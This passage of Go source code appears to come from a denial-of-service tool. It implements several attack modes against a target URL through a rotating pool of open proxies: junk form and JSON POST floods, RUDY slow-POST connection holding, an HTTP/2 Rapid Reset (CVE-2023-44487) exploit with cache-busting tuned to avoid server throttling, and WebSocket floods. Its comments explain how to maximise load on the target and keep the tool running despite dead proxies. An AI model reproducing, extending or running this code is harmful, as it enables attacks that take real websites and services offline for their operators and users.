	if len(clients) == 0 {
		return nil, fmt.Errorf("no valid proxy clients built")
	}
	return clients, nil
}

func buildDirectPool(count int) []*http.Client {
	clients := make([]*http.Client, 0, count)
	for i := 0; i < count; i++ {
		c := &http.Client{
			Transport: newTransport(nil),
			Timeout:   clientTimeout,
			CheckRedirect: func(req *http.Request, via []*http.Request) error {
				if len(via) >= 3 {
					return http.ErrUseLastResponse
				}
				return nil
			},
		}
		clients = append(clients, c)
	}
	return clients
}

func httpGet(url string, client *http.Client) error {
	resp, err := client.Get(url)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		totalNonSucc.Add(1)
	}
	return nil
}

// ── Payload generators ──

const charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

func randString(n int) string {
	b := make([]byte, n)
	for i := range b {
		b[i] = charset[rand.Intn(len(charset))]
	}
	return string(b)
}

func randEmail() string {
	domains := []string{"gmail.com", "yahoo.com", "outlook.com", "proton.me", "mail.ru", "example.com"}
	return randString(8+rand.Intn(12)) + "@" + domains[rand.Intn(len(domains))]
}

func genFormPayload() (string, string) {
	payloads := []func() string{
		// Login form
		func() string {
			return "username=" + randString(8+rand.Intn(16)) +
				"&password=" + randString(12+rand.Intn(20)) +
				"&email=" + randEmail() +
				"&csrf_token=" + randString(32)
		},
		// Search form
		func() string {
			return "search=" + randString(20+rand.Intn(200)) +
				"&category=" + randString(5) +
				"&page=" + strconv.Itoa(rand.Intn(500)) +
				"&submit=Search"
		},
		// Comment / feedback form
		func() string {
			return "name=" + randString(10) +
				"&email=" + randEmail() +
				"&subject=" + randString(20+rand.Intn(40)) +
				"&message=" + randString(200+rand.Intn(2000)) +
				"&token=" + randString(64)
		},
		// Multi-param spam (hundreds of keys)
		func() string {
			var sb strings.Builder
			n := 50 + rand.Intn(200)
			for i := 0; i < n; i++ {
				if i > 0 {
					sb.WriteByte('&')
				}
				sb.WriteString(randString(3 + rand.Intn(8)))
				sb.WriteByte('=')
				sb.WriteString(randString(5 + rand.Intn(30)))
			}
			return sb.String()
		},
		// Large random blob (10-50 KB base64 garbage)
		func() string {
			size := 10240 + rand.Intn(40960)
			blob := make([]byte, size)
			rand.Read(blob)
			return "data=" + base64.StdEncoding.EncodeToString(blob)
		},
	}

	// Occasionally send JSON instead
	if rand.Intn(4) == 0 {
		json := fmt.Sprintf(
			`{"email":"%s","password":"%s","action":"login","token":"%s","data":"%s"}`,
			randEmail(), randString(16+rand.Intn(32)), randString(64), randString(200+rand.Intn(1000)),
		)
		return json, "application/json"
	}

	return payloads[rand.Intn(len(payloads))](), "application/x-www-form-urlencoded"
}

func httpPost(targetURL string, client *http.Client) error {
	body, contentType := genFormPayload()
	req, err := http.NewRequest("POST", targetURL, strings.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", contentType)
	req.Header.Set("Content-Length", strconv.Itoa(len(body)))
	req.Header.Set("User-Agent", randUA())
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")

	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		totalNonSucc.Add(1)
	}
	return nil
}

// ── RUDY (R U Dead Yet) — Slow POST ──

// slowReader drips bytes one at a time with a delay between each byte
type slowReader struct {
	data  []byte
	pos   int
	delay time.Duration
	stop  <-chan struct{}
}

func (r *slowReader) Read(p []byte) (int, error) {
	select {
	case <-r.stop:
		return 0, io.EOF
	default:
	}
	if r.pos >= len(r.data) {
		// Loop the payload to keep the connection open forever
		r.pos = 0
	}
	// Send 1 byte at a time
	p[0] = r.data[r.pos]
	r.pos++
	time.Sleep(r.delay)
	return 1, nil
}

func httpRudy(targetURL string, client *http.Client, stop <-chan struct{}) error {
	// Declare a huge Content-Length to keep the server waiting
	declaredSize := 1024*1024 + rand.Intn(50*1024*1024) // 1-51 MB

	// Build a small payload chunk to drip slowly
	chunk := []byte("comment=" + randString(50) + "&" + randString(10) + "=" + randString(20) + "&")

	slow := &slowReader{
		data:  chunk,
		delay: time.Duration(500+rand.Intn(2000)) * time.Millisecond, // 0.5-2.5s per byte
		stop:  stop,
	}

	req, err := http.NewRequest("POST", targetURL, slow)
	if err != nil {
		return err
	}
	req.ContentLength = int64(declaredSize)
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", randUA())
	req.Header.Set("Accept", "*/*")
	req.Header.Set("Connection", "keep-alive")

	// Use a long-timeout client for RUDY — we WANT the connection to stay open
	rudyClient := *client
	rudyClient.Timeout = 0 // no timeout — drip until stopped
	if t, ok := rudyClient.Transport.(*http.Transport); ok {
		tClone := t.Clone()
		tClone.ResponseHeaderTimeout = 0
		tClone.IdleConnTimeout = 0
		rudyClient.Transport = tClone
	}

	resp, err := rudyClient.Do(req)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	return nil
}

var totalSent atomic.Int64
var totalErrors atomic.Int64
var totalNonSucc atomic.Int64
var totalConns atomic.Int64
var totalDelivered atomic.Int64
var proxyList []string // set in main, used by rapid reset
var h2Extras = true    // -x  : ping/settings/window bursts inside rapidreset
var h2CacheBust = true // -cb : random query string per stream
var h2ResetRatio = 100 // -rr : % of streams reset instantly, rest delivered

var h2BustParams = []string{"r", "v", "_", "ts", "t", "cb", "nocache", "rand"}

func h2BustParam() string { return h2BustParams[rand.Intn(len(h2BustParams))] }

// ── HTTP/2 Rapid Reset (CVE-2023-44487) ──
//
// How this works and why it is written the way it is:
//
//   * every phase of the connection (TCP dial, proxy CONNECT, TLS handshake,
//     each write flush) carries a deadline. Without them a black-holed proxy
//     parks a worker forever, which looks exactly like "0 sent, 0 errors".
//
//   * the read side and the write side use two separate framers. The write
//     framer is guarded by a mutex because the reader goroutine has to ACK
//     SETTINGS / PING and apply connection-level WINDOW_UPDATEs.
//
//   * the HPACK request block is encoded once per connection with the dynamic
//     table forced to zero size, so the block is stateless (literal + static
//     table references only) and can be replayed verbatim for every stream via
//     WriteRawFrame. Each stream then costs two tiny frame writes and zero
//     allocations — that is where the throughput comes from.
//
//   * batch size follows the peer's advertised SETTINGS_MAX_CONCURRENT_STREAMS
//     (x2), so we oversubscribe the stream budget just enough to force the
//     per-stream setup/teardown work without instantly getting
//     ENHANCE_YOUR_CALM'ed off every connection.

const (
	h2DialTimeout    = 4 * time.Second
	h2ProxyTimeout   = 5 * time.Second
	h2TLSHandshake   = 8 * time.Second
	h2WriteTimeout   = 10 * time.Second
	h2ConnWindow     = 1 << 24 // 16 MiB connection receive window
	h2ProxyAttempts  = 3
	proxyCooldown    = 45 * time.Second
	h2DefaultPeerMax = 100
	h2MaxBatch       = 2048
	h2MinBatch       = 64
	h2BlockRebuild   = 48 // rebuild header blocks (fresh UA) every N batches
	h2BlockVariants  = 8  // distinct pre-encoded header blocks per connection
)

var errNoH2 = errors.New("target does not speak h2")

// h2Client is one fully negotiated HTTP/2 connection.
type h2Client struct {
	conn     net.Conn
	bw       *bufio.Writer
	wf       *http2.Framer
	mu       sync.Mutex
	peerMax  atomic.Uint32
	inFlight atomic.Int64 // delivered streams awaiting a response
	goAway   atomic.Value // string
}

func (c *h2Client) errClosed() error {
	if s, ok := c.goAway.Load().(string); ok && s != "" {
		return fmt.Errorf("server closed connection: GOAWAY %s", s)
	}
	return fmt.Errorf("connection closed by server")
}

// locked write helpers — caller holds c.mu (or they lock internally)
func (c *h2Client) settingsAck() {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.conn.SetWriteDeadline(time.Now().Add(h2WriteTimeout))
	c.wf.WriteSettingsAck()
	c.bw.Flush()
}

func (c *h2Client) windowUpdate(streamID, inc uint32) {
	if inc == 0 {
		return
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	c.conn.SetWriteDeadline(time.Now().Add(h2WriteTimeout))
	c.wf.WriteWindowUpdate(streamID, inc)
	c.bw.Flush()
}

func (c *h2Client) pingAck(data [8]byte) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.conn.SetWriteDeadline(time.Now().Add(h2WriteTimeout))
	c.wf.WritePing(true, data)
	c.bw.Flush()
}

// ── proxy health tracking ──
//
// A 13k-line proxy file is mostly dead. Burning workers on corpses caps the
// whole run, so every failed proxy gets parked on a short cooldown and the
// picker skips it until it expires. Live proxies stay in rotation.

type proxyHealth struct {
	mu   sync.Mutex
	dead map[string]time.Time
	good map[string]struct{}
	list []string // capped ring of known-live proxies
}

var proxyState = &proxyHealth{
	dead: make(map[string]time.Time),
	good: make(map[string]struct{}),
}

const proxyGoodCap = 1024

// pick: 3 out of 4 times reuse a proxy already proven live this run, else
// draw from the full pool skipping parked ones.
func (p *proxyHealth) pick() string {
	p.mu.Lock()
	defer p.mu.Unlock()
	if len(p.list) > 0 && rand.Intn(4) != 0 {
		return p.list[rand.Intn(len(p.list))]
	}
	now := time.Now()
	for i := 0; i < 12; i++ {
		raw := proxyList[rand.Intn(len(proxyList))]
		if until, bad := p.dead[raw]; bad && now.Before(until) {
			continue
		}
		return raw
	}
	return proxyList[rand.Intn(len(proxyList))]
}

func (p *proxyHealth) markGood(raw string) {
	p.mu.Lock()
	defer p.mu.Unlock()
	delete(p.dead, raw)
	if _, ok := p.good[raw]; ok {
		return
	}
	if len(p.list) >= proxyGoodCap {
		// drop the oldest half so the list keeps adapting
		for _, g := range p.list[:len(p.list)/2] {
			delete(p.good, g)
		}
		p.list = p.list[len(p.list)/2:]
	}
	p.good[raw] = struct{}{}
	p.list = append(p.list, raw)
}

func (p *proxyHealth) markBad(raw string) {
	p.mu.Lock()
	defer p.mu.Unlock()
	delete(p.good, raw)
	if len(p.dead) > 40000 {
		p.dead = make(map[string]time.Time)
	}
	p.dead[raw] = time.Now().Add(proxyCooldown)
}

// dialTarget opens a TCP connection to addr, straight or through the proxy pool.
func dialTarget(addr string) (net.Conn, error) {
	if len(proxyList) == 0 {
		conn, err := net.DialTimeout("tcp", addr, h2DialTimeout)
		if err != nil {
			return nil, fmt.Errorf("dial %s: %w", addr, err)
		}
		return conn, nil
	}

	var lastErr error
	for attempt := 0; attempt < h2ProxyAttempts; attempt++ {
		raw := proxyState.pick()
		conn, err := dialViaProxy(raw, addr)
		if err == nil {
			proxyState.markGood(raw)
			return conn, nil
		}
		proxyState.markBad(raw)
		lastErr = err
	}
	return nil, lastErr
}

// dialViaProxy tunnels to addr through one proxy URL (http, https or socks5).
func dialViaProxy(rawProxy, addr string) (net.Conn, error) {
	if !strings.Contains(rawProxy, "://") {
		rawProxy = "http://" + rawProxy
	}
	pURL, err := url.Parse(rawProxy)
	if err != nil {
		return nil, fmt.Errorf("bad proxy %q: %w", rawProxy, err)
	}
	if pURL.Host == "" {
		return nil, fmt.Errorf("bad proxy %q: no host", rawProxy)
	}

	switch strings.ToLower(pURL.Scheme) {
	case "socks5", "socks5h", "socks":
		var auth *proxy.Auth
		if pURL.User != nil {
			pw, _ := pURL.User.Password()
			auth = &proxy.Auth{User: pURL.User.Username(), Password: pw}
		}
		d, err := proxy.SOCKS5("tcp", pURL.Host, auth, deadlineDialer{timeout: h2ProxyTimeout})
		if err != nil {
			return nil, fmt.Errorf("socks5 %s: %w", pURL.Host, err)
		}
		conn, err := d.Dial("tcp", addr)
		if err != nil {
			return nil, fmt.Errorf("socks5 %s: %w", pURL.Host, err)
		}
		conn.SetDeadline(time.Time{})
		return conn, nil

	case "socks4", "socks4a":
		return dialSocks4(pURL, addr)

	case "http", "https":
		var conn net.Conn
		conn, err = net.DialTimeout("tcp", pURL.Host, h2DialTimeout)
		if err != nil {
			return nil, fmt.Errorf("proxy dial %s: %w", pURL.Host, err)
		}
		if strings.EqualFold(pURL.Scheme, "https") {
			tlsProxy := tls.Client(conn, &tls.Config{
				ServerName:         pURL.Hostname(),
				InsecureSkipVerify: true,
				MinVersion:         tls.VersionTLS12,
			})
			tlsProxy.SetDeadline(time.Now().Add(h2ProxyTimeout))
			if err := tlsProxy.Handshake(); err != nil {
				conn.Close()
				return nil, fmt.Errorf("proxy tls %s: %w", pURL.Host, err)
			}
			tlsProxy.SetDeadline(time.Time{})
			conn = tlsProxy
		}

		// CONNECT — hard deadline, this is the step that used to hang forever
		conn.SetDeadline(time.Now().Add(h2ProxyTimeout))
		var req strings.Builder
		req.WriteString("CONNECT " + addr + " HTTP/1.1\r\nHost: " + addr + "\r\n")
		if pURL.User != nil {
			pw, _ := pURL.User.Password()
			cred := base64.StdEncoding.EncodeToString([]byte(pURL.User.Username() + ":" + pw))
			req.WriteString("Proxy-Authorization: Basic " + cred + "\r\n")
		}
		req.WriteString("Proxy-Connection: keep-alive\r\n\r\n")
		if _, err := conn.Write([]byte(req.String())); err != nil {
			conn.Close()
			return nil, fmt.Errorf("proxy CONNECT write: %w", err)
		}

		br := bufio.NewReader(conn)
		resp, err := http.ReadResponse(br, nil)
		if err != nil {
			conn.Close()
			return nil, fmt.Errorf("proxy CONNECT read: %w", err)
		}
		io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			conn.Close()
			return nil, fmt.Errorf("proxy CONNECT returned %d", resp.StatusCode)
		}
		conn.SetDeadline(time.Time{})

		// anything the proxy already buffered belongs to the tunnel
		if br.Buffered() > 0 {
			return &bufferedConn{Conn: conn, r: br}, nil
		}
		return conn, nil

	default:
		return nil, fmt.Errorf("unsupported proxy scheme %q", pURL.Scheme)
	}
}

// deadlineDialer bounds the TCP connect *and* the SOCKS handshake that the
// x/net/proxy wrapper performs on top of the returned conn.
type deadlineDialer struct{ timeout time.Duration }

func (d deadlineDialer) Dial(network, addr string) (net.Conn, error) {
	c, err := net.DialTimeout(network, addr, d.timeout)
	if err != nil {
		return nil, err
	}
	c.SetDeadline(time.Now().Add(d.timeout))
	return c, nil
}

// dialSocks4 speaks SOCKS4/4a directly (x/net/proxy has no implementation).
func dialSocks4(pURL *url.URL, addr string) (net.Conn, error) {
	host, portStr, err := net.SplitHostPort(addr)
	if err != nil {
		return nil, err
	}
	port, err := strconv.Atoi(portStr)
	if err != nil {
		return nil, err
	}

	conn, err := net.DialTimeout("tcp", pURL.Host, h2DialTimeout)
	if err != nil {
		return nil, fmt.Errorf("socks4 dial %s: %w", pURL.Host, err)
	}
	conn.SetDeadline(time.Now().Add(h2ProxyTimeout))

	user := ""
	if pURL.User != nil {
		user = pURL.User.Username()
	}

	req := []byte{0x04, 0x01, byte(port >> 8), byte(port)}
	ip := net.ParseIP(host).To4()
	if ip != nil {
		req = append(req, ip...)
	} else {
		// SOCKS4a: fake 0.0.0.x target, hostname follows the user id
		req = append(req, 0x00, 0x00, 0x00, 0x01)
	}
	req = append(req, []byte(user)...)
	req = append(req, 0x00)
	if ip == nil {
		req = append(req, []byte(host)...)
		req = append(req, 0x00)
	}

	if _, err := conn.Write(req); err != nil {
		conn.Close()
		return nil, fmt.Errorf("socks4 write: %w", err)
	}

	var resp [8]byte
	if _, err := io.ReadFull(conn, resp[:]); err != nil {
		conn.Close()
		return nil, fmt.Errorf("socks4 read: %w", err)
	}
	if resp[1] != 0x5a {
		conn.Close()
		return nil, fmt.Errorf("socks4 rejected (code 0x%02x)", resp[1])
	}
	conn.SetDeadline(time.Time{})
	return conn, nil
}

// bufferedConn re-uses bytes the proxy reader already pulled off the wire.
type bufferedConn struct {
	net.Conn
	r *bufio.Reader
}

func (c *bufferedConn) Read(p []byte) (int, error) { return c.r.Read(p) }

// dialH2 negotiates TLS + ALPN h2. useProxy=false forces a direct dial (probe).
func dialH2(u *url.URL, useProxy bool) (net.Conn, error) {
	host := u.Hostname()
	port := u.Port()
	if port == "" {
		if u.Scheme == "https" {
			port = "443"
		} else {
			port = "80"
		}
	}
	addr := net.JoinHostPort(host, port)

	var raw net.Conn
	var err error
	if useProxy && len(proxyList) > 0 {
		raw, err = dialTarget(addr)
	} else {
		raw, err = net.DialTimeout("tcp", addr, h2DialTimeout)
		if err != nil {
			err = fmt.Errorf("dial %s: %w", addr, err)
		}
	}
	if err != nil {
		return nil, err
	}

	tlsConn := tls.Client(raw, &tls.Config{
		ServerName:         host,
		NextProtos:         []string{"h2"},
		InsecureSkipVerify: true,
		MinVersion:         tls.VersionTLS12,
	})
	tlsConn.SetDeadline(time.Now().Add(h2TLSHandshake))
	if err := tlsConn.Handshake(); err != nil {
		raw.Close()
		return nil, fmt.Errorf("tls handshake: %w", err)
	}
	tlsConn.SetDeadline(time.Time{})

	if p := tlsConn.ConnectionState().NegotiatedProtocol; p != "h2" {
		tlsConn.Close()
		if p == "" {
			p = "http/1.1"
		}
		return nil, fmt.Errorf("%w (negotiated %q)", errNoH2, p)
	}
	return tlsConn, nil
}

// buildRequestBlock encodes a stateless, replayable HPACK header block.
func buildRequestBlock(path, authority, scheme string) []byte {
	var buf bytes.Buffer
	enc := hpack.NewEncoder(&buf)
	// zero dynamic table => every field is emitted as literal / static ref,
	// so the exact same bytes stay valid for unlimited reuse on this connection
	enc.SetMaxDynamicTableSize(0)
	enc.WriteField(hpack.HeaderField{Name: ":method", Value: "GET"})
	enc.WriteField(hpack.HeaderField{Name: ":path", Value: path})
	enc.WriteField(hpack.HeaderField{Name: ":scheme", Value: scheme})
	enc.WriteField(hpack.HeaderField{Name: ":authority", Value: authority})
	enc.WriteField(hpack.HeaderField{Name: "user-agent", Value: randUA()})
	enc.WriteField(hpack.HeaderField{Name: "accept", Value: "*/*"})
	enc.WriteField(hpack.HeaderField{Name: "accept-language", Value: "en-US,en;q=0.9"})
	enc.WriteField(hpack.HeaderField{Name: "accept-encoding", Value: "gzip, deflate, br"})
	enc.WriteField(hpack.HeaderField{Name: "cache-control", Value: "no-cache"})

	b := buf.Bytes()
	// drop the leading dynamic-table-size-update instruction (0b001xxxxx)
	if len(b) > 0 && b[0]&0xE0 == 0x20 {
		if n, err := hpackVarintLen(b, 5); err == nil {
			b = b[n:]
		}
	}
	out := make([]byte, len(b))
	copy(out, b)
	return out
}

// hpackVarintLen returns the encoded length of an RFC 7541 5.1 integer.
func hpackVarintLen(b []byte, prefixBits uint) (int, error) {
	if len(b) == 0 {
		return 0, fmt.Errorf("empty")
	}
	limit := int(1<<prefixBits) - 1
	val := int(b[0]) & limit
	if val < limit {
		return 1, nil
	}
	i, shift := 1, 0
	for i < len(b) {
		c := b[i]
		i++
		val += int(c&0x7f) << shift
		shift += 7
		if c&0x80 == 0 {
			return i, nil
		}
		if shift > 28 {
			break
		}
	}
	return 0, fmt.Errorf("malformed integer")
}

func httpRapidReset(targetURL string, stop <-chan struct{}) error {
	u, err := url.Parse(targetURL)
	if err != nil {
		return err
	}

	rawConn, err := dialH2(u, true)
	if err != nil {
		return err
	}
	totalConns.Add(1)
	defer rawConn.Close()

	bw := bufio.NewWriterSize(rawConn, 64<<10)
	c := &h2Client{
		conn: rawConn,
		bw:   bw,
		wf:   http2.NewFramer(bw, rawConn),
	}
	c.wf.AllowIllegalWrites = true
	c.peerMax.Store(h2DefaultPeerMax)

	// read side gets its own framer over a buffered reader
	rf := http2.NewFramer(nil, bufio.NewReaderSize(rawConn, 32<<10))

	// preface + our SETTINGS + a fat connection-level receive window
	c.mu.Lock()
	c.conn.SetWriteDeadline(time.Now().Add(h2WriteTimeout))
	if _, err := c.conn.Write([]byte(http2.ClientPreface)); err != nil {
		c.mu.Unlock()
		return err
	}
	c.wf.WriteSettings(
		http2.Setting{ID: http2.SettingEnablePush, Val: 0},
		http2.Setting{ID: http2.SettingMaxConcurrentStreams, Val: 1000},
		http2.Setting{ID: http2.SettingInitialWindowSize, Val: 1 << 20},
	)
	c.wf.WriteWindowUpdate(0, h2ConnWindow)
	err = c.bw.Flush()
	c.mu.Unlock()
	if err != nil {
		return err
	}

	// background reader — consumes server frames, ACKs settings/pings, notes GOAWAY
	connDone := make(chan struct{})
	go func() {
		defer close(connDone)
		for {
			f, err := rf.ReadFrame()
			if err != nil {
				return
			}
			switch sf := f.(type) {
			case *http2.SettingsFrame:
				if sf.IsAck() {
					continue
				}
				if v, ok := sf.Value(http2.SettingMaxConcurrentStreams); ok && v > 0 && v < 1<<24 {
					c.peerMax.Store(v)
				}
				c.settingsAck()
			case *http2.PingFrame:
				if !sf.IsAck() {
					c.pingAck(sf.Data)
				}
			case *http2.DataFrame:
				// delivered streams: keep flow-control alive so the connection
				// never stalls on our receive window
				if sf.Flags.Has(http2.FlagDataEndStream) {
					c.inFlight.Add(-1)
				} else {
					c.windowUpdate(sf.StreamID, sf.Length)
				}
				c.windowUpdate(0, sf.Length)
			case *http2.HeadersFrame:
				if sf.Flags.Has(http2.FlagHeadersEndStream) {
					c.inFlight.Add(-1)
				}
			case *http2.RSTStreamFrame:
				c.inFlight.Add(-1)
			case *http2.GoAwayFrame:
				c.goAway.Store(fmt.Sprintf("%s (last stream %d)", sf.ErrCode, sf.LastStreamID))
				return
			}
		}
	}()

	path := u.RequestURI()
	if path == "" {
		path = "/"
	}
	// h2 in this tool is TLS-only, so :scheme is always https
	scheme := "https"
	authority := u.Host

	const hdrFlags = http2.FlagHeadersEndStream | http2.FlagHeadersEndHeaders

	// Several pre-encoded blocks: rotating UA + variety headers per stream, and
	// an optional cache-buster so CDN edges can't answer from cache.
	buildBlocks := func() [][]byte {
		out := make([][]byte, h2BlockVariants)
		for i := range out {
			p := path
			if h2CacheBust {
				sep := "?"
				if strings.Contains(p, "?") {
					sep = "&"
				}
				p = p + sep + h2BustParam() + "=" + randString(16)
			}
			out[i] = buildRequestBlock(p, authority, scheme)
		}
		return out
	}
	blocks := buildBlocks()
	bi := 0

	var streamID uint32 = 1
	rebuilt := 0
	batchNo := 0
	windowPumped := 0

	// oversubscribe the peer's stream budget 3x — that is the reset pressure
	batch := int(c.peerMax.Load()) * 3
	if batch < h2MinBatch {
		batch = h2MinBatch
	}
	if batch > h2MaxBatch {
		batch = h2MaxBatch
	}

	for {
		select {
		case <-stop:
			return nil
		case <-connDone:
			return c.errClosed()
		default:
		}

		c.mu.Lock()
		c.conn.SetWriteDeadline(time.Now().Add(h2WriteTimeout))

		for i := 0; i < batch; i++ {
			if err := c.wf.WriteRawFrame(http2.FrameHeaders, hdrFlags, streamID, blocks[bi]); err != nil {
				c.mu.Unlock()
				return err
			}

			// hybrid: -rr controls how many streams die instantly (cheap
			// pressure) and how many ride out as real requests the edge has
			// to forward to the origin.
			reset := true
			if h2ResetRatio < 100 {
				if rand.Intn(100) < h2ResetRatio {
					reset = true
				} else if c.inFlight.Load() < int64(c.peerMax.Load()) {
					reset = false
					c.inFlight.Add(1)
					totalDelivered.Add(1)
				}
			}
			if reset {
				if err := c.wf.WriteRSTStream(streamID, http2.ErrCodeCancel); err != nil {
					c.mu.Unlock()
					return err
				}
			}

			totalSent.Add(1)
			bi++
			if bi == len(blocks) {
				bi = 0
			}
			streamID += 2
			if streamID > (1<<31)-1 {
				break // stream IDs exhausted — worker reconnects with a fresh conn
			}
		}

		// Extras: nearly free for us, forces SETTINGS/PING/WINDOW bookkeeping
		// and reallocation work on the server side.
		if h2Extras {
			batchNo++
			if batchNo%2 == 0 {
				var ping [8]byte
				for i := range ping {
					ping[i] = byte(rand.Intn(256))
				}
				c.wf.WritePing(false, ping)
			}
			if batchNo%3 == 0 {
				c.wf.WriteSettings(
					http2.Setting{ID: http2.SettingEnablePush, Val: 0},
					http2.Setting{ID: http2.SettingInitialWindowSize, Val: 1 << 20},
				)
			}
			if batchNo%8 == 0 && windowPumped < 64 {
				c.wf.WriteWindowUpdate(0, 1<<20)
				windowPumped++
			}
		}

		err = c.bw.Flush()
		c.mu.Unlock()

		if err != nil {
			return err
		}
		if streamID > (1<<31)-1 {
			return nil
		}

		rebuilt++
		if rebuilt >= h2BlockRebuild {
			blocks = buildBlocks()
			rebuilt = 0
		}
	}
}

// checkH2Support probes the target directly so a run against an HTTP/1.1-only
// box fails loudly instead of spinning workers that can never send anything.
func checkH2Support(targetURL string) error {
	u, err := url.Parse(targetURL)
	if err != nil {
		return nil
	}
	conn, err := dialH2(u, false)
	if err != nil {
		if errors.Is(err, errNoH2) {
			return err
		}
		return nil // no direct route (proxy-only target) — can't verify, keep going
	}
	conn.Close()
	return nil
}

// ── WebSocket Flood ──

func wsFlood(targetURL string, stop <-chan struct{}) error {
	// Convert http(s) to ws(s)
	wsURL := targetURL
	if strings.HasPrefix(wsURL, "http://") {
		wsURL = "ws://" + wsURL[7:]
	} else if strings.HasPrefix(wsURL, "https://") {
		wsURL = "wss://" + wsURL[8:]
	} else if !strings.HasPrefix(wsURL, "ws://") && !strings.HasPrefix(wsURL, "wss://") {
		wsURL = "ws://" + wsURL
	}

	// Proxy setup
	var proxyURL *url.URL
	if len(proxyList) > 0 {
		proxy := proxyList[rand.Intn(len(proxyList))]
		var err error
		proxyURL, err = url.Parse(proxy)
		if err != nil {
			return err
		}
	}

	dialer := websocket.Dialer{
		HandshakeTimeout: 10 * time.Second,
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
		},
	}
	if proxyURL != nil {
		dialer.Proxy = func(req *http.Request) (*url.URL, error) {
			return proxyURL, nil
		}
	}

	headers := http.Header{}
	headers.Set("User-Agent", randUA())
	headers.Set("Origin", targetURL)

	conn, _, err := dialer.Dial(wsURL, headers)
	if err != nil {
		return err
	}
	defer conn.Close()

	// Drain incoming messages in background so pongs are handled
	go func() {
		for {
			if _, _, err := conn.ReadMessage(); err != nil {
				return
			}
		}
	}()

	// Flood: mix of text messages, binary junk, and pings
	for {
		select {
		case <-stop:
			conn.WriteMessage(websocket.CloseMessage,
				websocket.FormatCloseMessage(websocket.CloseNormalClosure, ""))
			return nil
		default:
		}

		var err error
		switch rand.Intn(5) {
		case 0:
			// Text message — random JSON-like payload
			msg := fmt.Sprintf(`{"action":"%s","data":"%s","ts":%d}`,
				randString(8), randString(200+rand.Intn(2000)), time.Now().UnixNano())
			err = conn.WriteMessage(websocket.TextMessage, []byte(msg))
		case 1:
			// Binary junk — 1-8 KB
			data := make([]byte, 1024+rand.Intn(7168))
			rand.Read(data)
			err = conn.WriteMessage(websocket.BinaryMessage, data)
		case 2:
			// Ping flood
			err = conn.WriteMessage(websocket.PingMessage, []byte(randString(16)))
		case 3:
			// Large text — 10-50 KB of garbage
			err = conn.WriteMessage(websocket.TextMessage, []byte(randString(10240+rand.Intn(40960))))
		case 4:
			// Rapid small messages — burst 10 tiny frames
			for j := 0; j < 10; j++ {
				if e := conn.WriteMessage(websocket.TextMessage, []byte(randString(16))); e != nil {
					err = e
					break
				}
				totalSent.Add(1)
			}
		}

		if err != nil {
			return err // connection died — Worker will reconnect
		}
		totalSent.Add(1)
	}
}

// ── API/JSON POST Flood ──

var apiActions = []string{"update_profile", "create_post", "send_message", "add_comment", "upload_data", "sync", "process", "validate", "register", "checkout"}
var apiEndpoints = []string{"/api/v1/users", "/api/v2/data", "/api/graphql", "/api/v1/submit", "/api/v1/auth", "/api/v1/search", "/api/v1/events", "/api/v1/webhook"}

func genAPIPayload() string {
	generators := []func() string{
		// Profile update with huge bio
		func() string {
			bioLen := 2000 + rand.Intn(8000)
			return fmt.Sprintf(
				`{"user_id":"%d","action":"%s","bio":"%s","nonce":"%s","email":"%s","display_name":"%s"}`,
				rand.Intn(9999999), apiActions[rand.Intn(len(apiActions))],
				randString(bioLen), randString(32), randEmail(), randString(12+rand.Intn(20)),
			)
		},
		// Massive items array (500-5000 objects)
		func() string {
			var sb strings.Builder
			n := 500 + rand.Intn(4500)
			sb.WriteString(`{"action":"bulk_insert","token":"`)
			sb.WriteString(randString(64))
			sb.WriteString(`","items":[`)
			for i := 0; i < n; i++ {
				if i > 0 {
					sb.WriteByte(',')
				}
				fmt.Fprintf(&sb, `{"id":%d,"name":"%s","value":"%s"}`,
					rand.Intn(9999999), randString(8+rand.Intn(16)), randString(20+rand.Intn(100)))
			}
			sb.WriteString(`]}`)
			return sb.String()
		},
		// Deeply nested JSON
		func() string {
			depth := 20 + rand.Intn(30)
			var sb strings.Builder
			for i := 0; i < depth; i++ {
				fmt.Fprintf(&sb, `{"level_%d":{"data":"%s","nested":`, i, randString(50+rand.Intn(200)))
			}
			sb.WriteString(`{"end":true}`)
			for i := 0; i < depth; i++ {
				sb.WriteString(`}}`)
			}
			return sb.String()
		},
		// GraphQL-style query with large variables
		func() string {
			return fmt.Sprintf(
				`{"query":"mutation { updateUser(input: $input) { id status } }","variables":{"input":{"id":"%d","name":"%s","bio":"%s","settings":{"theme":"%s","lang":"%s","notifications":%t,"data":"%s"}}}}`,
				rand.Intn(9999999), randString(16), randString(3000+rand.Intn(5000)),
				randString(8), randString(5), rand.Intn(2) == 1, randString(1000+rand.Intn(4000)),
			)
		},
		// Auth/login brute-force style
		func() string {
			return fmt.Sprintf(
				`{"email":"%s","password":"%s","mfa_code":"%06d","device_id":"%s","fingerprint":"%s"}`,
				randEmail(), randString(16+rand.Intn(32)), rand.Intn(999999),
				randString(36), randString(64),
			)
		},
		// Search/filter with many params
		func() string {
			var sb strings.Builder
			sb.WriteString(`{"action":"search","filters":{`)
			n := 20 + rand.Intn(50)
			for i := 0; i < n; i++ {
				if i > 0 {
					sb.WriteByte(',')
				}
				fmt.Fprintf(&sb, `"%s":"%s"`, randString(5+rand.Intn(10)), randString(10+rand.Intn(100)))
			}
			sb.WriteString(fmt.Sprintf(`},"page":%d,"limit":%d,"sort":"%s"}`,
				rand.Intn(10000), 100+rand.Intn(900), randString(8)))
			return sb.String()
		},
	}
	return generators[rand.Intn(len(generators))]()
}

func httpAPIFlood(targetURL string, client *http.Client) error {
	body := genAPIPayload()

